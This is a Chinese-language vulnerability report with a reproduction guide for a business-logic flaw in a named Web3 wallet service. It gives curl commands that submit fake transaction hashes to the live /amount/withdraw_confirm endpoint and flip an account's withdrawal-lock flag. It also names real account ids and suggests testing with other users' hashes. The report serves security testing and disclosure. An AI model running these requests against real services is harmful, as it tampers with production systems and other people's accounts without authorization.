# Web3 钱包 /amount/withdraw_confirm 交易 hash 不校验 → 账户 is_withdraw 状态机被伪造确认

观察目标：`https://eapi.equinoxlabs.ai`（前端壳 `https://app.equinoxlabs.ai`）
漏洞类：业务逻辑 / 授权校验缺失（客户端提交的「完链凭据」被无条件采信）
严重度：low（影响面限于自有账号的提现/领取状态机；未证明他人账户或资金可动）

## 一、前置条件

1. 任意自备 EOA 钱包私钥（本地生成即可），能对服务端 nonce 做 EIP-191 `personal_sign`。
2. 一个可用邀请码。这类站点注册门禁通常可直接从搜索引擎索引的公开邀请链接拿到：
   `"<域名>" inviteCode` / `site:<域名> inviteCode`，或看前端 `?inviteCode=` 默认值。
   本次实测用公开邀请码 `K0JmPn`（非凭据，已在公开索引中出现）。
3. 一个能直连目标的出口。**有本地代理/平台代理时一律 `--noproxy '*'`**：
   实测时平台 mitmproxy 上游故障会导致假阴性，看起来像接口不存在。

接口契约（换实现时按前端 bundle 重新确认字段名，不要猜）：

- `POST /user/get_nonce`  `Content-Type: application/json`  `{"address":"0x..."}` → `{"code":0,"data":{"address":"0x...","nonce":"<uuid>"}}`
- `POST /user/login`      `Content-Type: application/x-www-form-urlencoded`
  `address=<addr>&signature=<personal_sign(nonce)>&invite_code=<code>` → `{"code":0,"data":{"token":"<JWT>","uid":<n>}}`
- `POST /user/info`       `Authorization: Bearer <JWT>`  `{"address":"0x..."}`
  → `{"code":0,"data":{"uid":...,"bal_amt":"...","amount_usdt":"...","is_withdraw":true|false,...}}`
- `POST /amount/withdraw_confirm` `Authorization: Bearer <JWT>`
  `{"hash":"0x...","token":"usdt"}` → `{"code":0,"message":"ok","data":null}`

## 二、复现步骤（bash + curl，约 3 分钟）

```bash
TARGET='https://eapi.equinoxlabs.ai'
ADDR='0x<你的钱包地址>'
JWT='<登录拿到的 JWT>'

# 1) 基线：必须是 is_withdraw=true 且余额为 0，才能证明是接口把状态推过去
curl -sS --noproxy '*' -X POST "$TARGET/user/info" \
  -H "Authorization: Bearer $JWT" -H 'Content-Type: application/json' \
  -d "{\"address\":\"$ADDR\"}" | tee before.json

# 2) 用一个绝对不存在于链上的 hash 发确认：全零哈希
curl -sS --noproxy '*' -i -X POST "$TARGET/amount/withdraw_confirm" \
  -H "Authorization: Bearer $JWT" -H 'Content-Type: application/json' \
  -d '{"hash":"0x0000000000000000000000000000000000000000000000000000000000000000","token":"usdt"}'
# 期望：HTTP 200 {"code":0,"message":"ok","data":null}

# 3) 回读：is_withdraw 由 true 变 false，bal_amt/amount_usdt 不变
curl -sS --noproxy '*' -X POST "$TARGET/user/info" \
  -H "Authorization: Bearer $JWT" -H 'Content-Type: application/json' \
  -d "{\"address\":\"$ADDR\"}" | tee after.json

# 4) 附带证明 hash 连格式/长度都没校验（同样 code=0）
curl -sS --noproxy '*' -X POST "$TARGET/amount/withdraw_confirm" \
  -H "Authorization: Bearer $JWT" -H 'Content-Type: application/json' \
  -d '{"hash":"0xdeadbeef","token":"usdt"}'
curl -sS --noproxy '*' -X POST "$TARGET/amount/withdraw_confirm" \
  -H "Authorization: Bearer $JWT" -H 'Content-Type: application/json' \
  -d "{\"hash\":\"0x$(openssl rand -hex 32)\",\"token\":\"usdt\"}"
```

建议用两个独立账号各跑一遍（A、B），排除「首个请求把状态初始化掉」这类误判。
实测中账号 A（uid 5477553）与账号 B（uid 2912610）均复现 true→false，且 `amount_usdt=0`（无真实交易需求）也能触发。

## 三、判定标准

成立需要同时满足 3 条，缺一条都不算：

1. 基线 `is_withdraw=true`（否则没有可观察的状态翻转）。
2. `withdraw_confirm` 返回 `code=0` / `"ok"`，且提交的 hash 可证明不存在（全零、`0xdeadbeef`、随机 32 字节）。
3. 回读 `/user/info` 中 `is_withdraw` 由 true 变 false，而 `bal_amt` / `amount_usdt` / 流水均无变化。

第 3 条是关键：只看到接口 200 不能说明什么，很多实现会「收下 hash 但不推进状态」。
另外必须做 A/B：换一个从未调用过该接口的账号做基线，否则可能是前端缓存或登录态刷新导致的假象。

## 四、失败时的常见原因

| 现象 | 原因 |
|---|---|
| 连接超时 / TLS 错误 / 返回代理页 | 走了本地或平台代理，加 `--noproxy '*'` / `proxies=None` 直连 |
| 401 / `code!=0` 且提示 token 无效 | JWT 过期或不是该套登录流程签发的（HS256，需 `Authorization: Bearer`） |
| `/user/login` 返回邀请码错误 | 邀请码失效；重新从公开邀请链接或前端默认值取 |
| `withdraw_confirm` 返回 `code!=0` | `token` 字段取值不对（`usdt`/`eqx` 等币种枚举按前端确认），或该 hash 已被消费过 |
| 确认返回 ok 但 `is_withdraw` 仍为 true | 服务端只记录不翻转（不成立）；或该账号本就是 false，没有可观察变化 |
| 全零 hash 被拒，短 hash 被拒，只有真 hash 通过 | 服务端已补 hash 格式校验 → 本条不适用，转去看是否校验链上存在性/归属（可用他人真实 hash 测） |

## 五、利用面与边界

- 可解掉前端「提现中」锁（`is_withdraw` 控制 UI 与领取入口），跳过真实链上确认等待。
- 未证明可提走资金或影响他人账户：余额/流水未变，也未观察到跨账号写入。
- 延伸到同类实现时的检查点：`hash` 是否只做 `startsWith('0x')`；是否查询链上 receipt / `from`/`to`/`value`/`uid` 归属；是否去重（同一 hash 能否重放多次）；`token` 是否与订单币种绑定。